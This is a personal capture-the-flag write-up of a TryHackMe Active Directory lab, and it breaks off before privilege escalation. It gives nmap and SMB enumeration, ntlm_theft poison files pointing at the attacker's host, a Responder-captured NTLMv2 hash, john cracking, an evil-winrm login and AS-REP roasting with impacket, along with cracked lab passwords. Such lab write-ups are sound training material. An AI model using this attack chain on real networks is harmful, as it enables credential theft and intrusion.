# Attacktive Directory
- Platform:  THM
- Link: [https://www.hacksmarter.org/courses/f618f837-3060-40a3-81cf-31beeaadf37a/take](https://tryhackme.com/room/resetui)
- OS:  
- Tags: AD

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.


DOMAIN=thm.corp
IP=10.113.181.188
USER=
PASS=

## Enumeration 

### Basic Nmap

```
nmap -p53,464,593,3268,49671,49675,49694,49700 -sCV  -Pn  -sT  $IP -T4 --min-rate 4000
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-29 17:00 +0800
Nmap scan report for 10.113.181.188
Host is up (0.21s latency).

PORT      STATE SERVICE    VERSION
53/tcp    open  domain     Simple DNS Plus
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http Microsoft Windows RPC over HTTP 1.0
3268/tcp  open  ldap       Microsoft Windows Active Directory LDAP (Domain: thm.corp, Site: Default-First-Site-Name)
49671/tcp open  ncacn_http Microsoft Windows RPC over HTTP 1.0
49675/tcp open  msrpc      Microsoft Windows RPC
49694/tcp open  msrpc      Microsoft Windows RPC
49700/tcp open  msrpc      Microsoft Windows RPC
Service Info: Host: HAYSTACK; OS: Windows; CPE: cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 69.93 seconds

```

### First **breakthrough**

```
nxc smb $IP -u 'guest' -p '' --shares 
SMB         10.113.181.188  445    HAYSTACK         [*] Windows 10 / Server 2019 Build 17763 x64 (name:HAYSTACK) (domain:thm.corp) (signing:True) (SMBv1:None) (Null Auth:True)                                                                                                                                         
SMB         10.113.181.188  445    HAYSTACK         [+] thm.corp\guest: 
SMB         10.113.181.188  445    HAYSTACK         [-] Provided Neo4J credentials (neo4j:bloodhoundcommunityedition) are not valid.
SMB         10.113.181.188  445    HAYSTACK         [*] Enumerated shares
SMB         10.113.181.188  445    HAYSTACK         Share           Permissions     Remark
SMB         10.113.181.188  445    HAYSTACK         -----           -----------     ------
SMB         10.113.181.188  445    HAYSTACK         ADMIN$                          Remote Admin
SMB         10.113.181.188  445    HAYSTACK         C$                              Default share
SMB         10.113.181.188  445    HAYSTACK         Data            `READ,WRITE`      
SMB         10.113.181.188  445    HAYSTACK         IPC$            READ            Remote IPC
SMB         10.113.181.188  445    HAYSTACK         NETLOGON                        Logon server share 
SMB         10.113.181.188  445    HAYSTACK         SYSVOL                          Logon server share 

```

### responder poison

#### Generate the Posion Files

```
ntlm_theft.py --generate all --server 192.168.149.100 --filename anyname2

```

####  Put  `.lnk`、`scf`、`icon.url` until the responder catch something

```
[SMB] NTLMv2-SSP Hash     : AUTOMATE::THM:388d0ea8bdee0be7:91C2228F290A2BFB81F83156F0678913:0101000000000000006F6CD7B797DD011362136EE44C4A3C0000000002000800480059004B00550001001E00570049004E002D005700410032004700480031005500520036004100300004003400570049004E002D00570041003200470048003100550052003600410030002E00480059004B0055002E004C004F00430041004C0003001400480059004B0055002E004C004F00430041004C0005001400480059004B0055002E004C004F00430041004C0007000800006F6CD7B797DD01060004000200000008003000300000000000000001000000002000007CA005905DFEB8B1B2DF7E2E12FA1AED2F414732C1AA5B5DDAFD96DBDA1946D60A001000000000000000000000000000000000000900280063006900660073002F003100390032002E003100360038002E003100340039002E003100300030000000000000000000                                            
```

#### Crack the hash

```
cat hash_responder 
AUTOMATE::THM:388d0ea8bdee0be7:91C2228F290A2BFB81F83156F0678913:0101000000000000006F6CD7B797DD011362136EE44C4A3C0000000002000800480059004B00550001001E00570049004E002D005700410032004700480031005500520036004100300004003400570049004E002D00570041003200470048003100550052003600410030002E00480059004B0055002E004C004F00430041004C0003001400480059004B0055002E004C004F00430041004C0005001400480059004B0055002E004C004F00430041004C0007000800006F6CD7B797DD01060004000200000008003000300000000000000001000000002000007CA005905DFEB8B1B2DF7E2E12FA1AED2F414732C1AA5B5DDAFD96DBDA1946D60A001000000000000000000000000000000000000900280063006900660073002F003100390032002E003100360038002E003100340039002E003100300030000000000000000000
                                                                                                                                                            
┌──(kali㉿kali)-[~/git/oscp-walkthroughs/AD/Reset]
└─$ john hash_responder --wordlist=/usr/share/wordlists/rockyou.txt 
Using default input encoding: UTF-8
Loaded 1 password hash (netntlmv2, NTLMv2 C/R [MD4 HMAC-MD5 32/64])
Will run 5 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
Passw0rd1        (AUTOMATE)     
1g 0:00:00:00 DONE (2026-12-29 17:26) 11.11g/s 3640Kp/s 3640Kc/s 3640KC/s 24782478..01diva
Use the "--show --format=netntlmv2" options to display all of the cracked passwords reliably
Session completed. 

```

DOMAIN=thm.corp
IP=10.113.181.188
USER=AUTOMATE
PASS=Passw0rd1


## Initial Access 

### First Flag

```
evil-winrm -i $IP -u "$USER" -p "$PASS"
                                        

*Evil-WinRM* PS C:\Users\automate\Documents> cd ..
*Evil-WinRM* PS C:\Users\automate> cd desktop
*Evil-WinRM* PS C:\Users\automate\desktop> ls


    Directory: C:\Users\automate\desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-a----        6/21/2016   3:36 PM            527 EC2 Feedback.website
-a----        6/21/2016   3:36 PM            554 EC2 Microsoft Windows Guide.website
-a----        6/16/2023   4:35 PM             31 user.txt




```

## Post Exploitation 

#### Emulate with Bloodhound

##### AS-Rep
![](assets/Pasted%20image%2020261229174058.png)

##### Kerbroasting


![](assets/Pasted%20image%2020261229174244.png)

**The  Kerbroasting Hash can not be cracked directory, So I need to try As-rep from scratch**

#### As-rep with credentials 

```
impacket-GetNPUsers  $DOMAIN/$USER:$PASS -dc-ip $IP -request -format john -outputfile asrep_hash.txt
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

Name           MemberOf                                                      PasswordLastSet             LastLogon                   UAC      
-------------  ------------------------------------------------------------  --------------------------  --------------------------  --------
ERNESTO_SILVA  CN=Gu-gerardway-distlist1,OU=AWS,OU=Stage,DC=thm,DC=corp      2023-07-19 00:21:44.224354  2026-12-29 17:56:25.882525  0x410200 
TABATHA_BRITT  CN=Gu-gerardway-distlist1,OU=AWS,OU=Stage,DC=thm,DC=corp      2023-08-22 04:32:59.571306  2026-12-29 17:56:26.288767  0x410200 
LEANN_LONG     CN=CH-ecu-distlist1,OU=Groups,OU=OGC,OU=Stage,DC=thm,DC=corp  2023-07-19 00:21:44.161807  2026-12-29 17:56:26.757515  0x410200 



$krb5asrep$ERNESTO_SILVA@THM.CORP:66bc0b7a46221f06b41a0e083e2b4b85$07efaa55fe61a2ae8dd9ae58be626f340673f2190b06190cd191f26636072d424a3ab8be8597c78169e54f0da8406c9f6c9c9a65b855474bcc4cba1a496b034f5357a5ae721bbacbe5f280e51012aa6a6c06924af4d962af6647f01779d0f89d0a92a03c29fd1da3f61a8af3c8546d89d8db1b491714a9672260ca5f530722f397c702fb3fe7aeb5d0d2048c57f6c85d5e9f6cf8fbd7ca7a74bb8e01a23d5c377214e68eef3a226dd4e9e6e43e10a12ca1c08e5b82b877d36cebe711cfe6322371d193d5f26672361f2ff0188ec0274dc9378f8fe414fa1eba4c7b2ce6587e41b0349899
$krb5asrep$TABATHA_BRITT@THM.CORP:cd5175473cd8ff5020d61f3d3ce8eb72$55c5ae5f0c84086064145a49eaec2456508cc9bf9a0a3994b96f657a437d342c7f845a31d44142672071e43f293dbc5f16251ee1ca73224a206fbf3eabe2c47c8490d7350dcdff8978ded3b1bfb6d0cf1849a29e223eedd9faded0c39a1a45d94341700d11193183aad3a39747080fc4b518efd31f9b6822ad6a825c0bee4db056794ab4e7eb98d3f30413c8d86c71c4f6a399f82e878b4969c80e05d5fbdc8f967aaf13aaf2c3d134b1fa705c2d26a1eef71c7c230faa544ae4c0e0c8480f2593d2ce03eb99444998086a8f3013825414443bc9855cf41ec21fd06fe5a787edd1ca9fb3
$krb5asrep$LEANN_LONG@THM.CORP:a8f90d70e421cf39b8e088b25a03b280$7c62b8c6dbcdb4f524e4c6701b713c3258480bd245010cb8635b4b5c7370fdbea6f2702abb1d6059d239962b9fbbfa3c59e10e10bdf5a329006fc6cfd9636d590792f59a774fd8ac2fccb2d8abf1c276faec5c1fcd78dda5bf7753300926eed381693279b2bdbed53aeb62a97901cf7a198b221c3c903f56e65506862bcdb6abab44d8b25d13cddcaec969227b0f1f55403d98ad458657444f70757d2d0e6d11c9578841dcfe80cad598446539fc8ab422ac5fabf8ec91e75427f7f2f36e986a519b17f35ddb54120d9346f68cb73cfbcf9d5f9ea51b0f3033b81a469fdd0f323ee82b6b

```

#### Crack the as-rep

```
john hash_ap_req --wordlist=/usr/share/wordlists/rockyou.txt 
Using default input encoding: UTF-8
Loaded 3 password hashes with 3 different salts (krb5asrep, Kerberos 5 AS-REP etype 17/18/23 [MD4 HMAC-MD5 RC4 / PBKDF2 HMAC-SHA1 AES 128/128 ASIMD 4x])
Will run 5 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
marlboro(1985)   ($krb5asrep$TABATHA_BRITT@THM.CORP)     
1g 0:00:00:12 DONE (2026-12-29 18:02) 0.08244g/s 1182Kp/s 2844Kc/s 2844KC/s "chinor23"..*7¡Vamos!
Use the "--show" option to display all of the cracked passwords reliably
Session completed. 

```

DOMAIN=thm.corp
IP=10.113.181.188
USER=TABATHA_BRITT
PASS=marlboro

#### Check it's right with BH
![](assets/Pasted%20image%2020261229181146.png)

**For the rest part , I thing it's kind of out of the space for OSCP**

## Privilege Escalation 




## Flags 
## Summary 
## References